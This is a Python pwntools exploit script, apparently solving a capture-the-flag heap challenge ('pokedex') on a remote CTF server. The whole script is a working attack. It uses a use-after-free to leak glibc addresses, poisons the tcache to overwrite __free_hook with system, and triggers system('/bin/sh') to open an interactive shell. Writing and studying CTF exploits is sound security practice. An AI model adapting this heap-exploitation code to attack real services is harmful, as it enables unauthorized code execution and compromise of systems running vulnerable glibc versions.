#!/usr/bin/env python3
from pwn import *

# Set up context
context.arch = 'amd64'
#context.log_level = 'debug'

# Offsets for glibc 2.27 
LIBC_OFFSETS = {
    'main_arena': 0x3ebca0,
    'free_hook': 0x3ed8e8,
    'system': 0x4f420,
}

# p = process('./pokedex')
p = remote('pwn.jeanne-hack-ctf.org', 9002)

def catch(slot, size, data=b'A'):
    p.sendlineafter(b'> ', b'1')
    p.sendlineafter(b'slot: ', str(slot).encode())
    p.sendlineafter(b'size: ', str(size).encode())
    p.sendlineafter(b'data: ', data)
    p.recvuntil(b'caught!')
    log.info(f"Caught Pokemon {slot} (size={size})")

def edit(slot, length, data):
    p.sendlineafter(b'> ', b'2')
    p.sendlineafter(b'slot: ', str(slot).encode())
    p.sendlineafter(b'length: ', str(length).encode())
    p.sendlineafter(b'data: ', data)
    p.recvuntil(b'updated!')
    log.info(f"Edited Pokemon {slot} (len={length})")

def release(slot):
    p.sendlineafter(b'> ', b'3')
    p.sendlineafter(b'slot: ', str(slot).encode())
    p.recvuntil(b'wild!')
    log.info(f"Released Pokemon {slot}")

def inspect(slot):
    p.sendlineafter(b'> ', b'4')
    p.sendlineafter(b'slot: ', str(slot).encode())
    data = p.recvuntil(b'=== POKEDEX ===', drop=True)
    log.info(f"Inspected Pokemon {slot}")
    lines = data.decode().strip().split('\n')[2:]
    return list(map(lambda e: e.split(':')[1].strip(), lines)) 

# Allocate 3 adjacent chunks (size > 0x500)
catch(0, 0x500)  # A
catch(1, 0x500)  # B 
catch(2, 0x80)   # C (small, prevents top coalescing)

# Free B -> goes to unsorted bin, fd/bk = main_arena pointers
release(1)

# UAF: inspect freed B to leak unsorted bin pointers
leak = inspect(1)
main_arena_leak = int(leak[0], 16) 
log.info(f"Leaked main_arena: 0x{main_arena_leak:016x}")

# Calculate libc base
libc_base = main_arena_leak - LIBC_OFFSETS['main_arena']
free_hook = libc_base + LIBC_OFFSETS['free_hook']
system = libc_base + LIBC_OFFSETS['system']
log.info(f"libc_base: 0x{libc_base:016x}")
log.info(f"__free_hook: 0x{free_hook:016x}")
log.info(f"system: 0x{system:016x}")

# Allocate two new chunks 
catch(3, 0x80)
catch(4, 0x80)

# Free them so they end in the Tcachebins 
release(3)
release(4)

# Forge a pointer to the free_hook 
edit(3, 0x80, p64(free_hook))

catch(5, 0x80)
# Prepare the payload for system
catch(6, 0x80, data=b'/bin/sh\x00')
# Allocate the last chunk which end up at the free_hook addr and put the address of system 
catch(7, 0x80, data=p64(system))

# Release the chunk 6, calling __free_hook("/bin/sh") -> system("/bin/sh")
p.sendlineafter(b'> ', b'3')
p.sendlineafter(b'slot: ', b'6')

p.interactive()

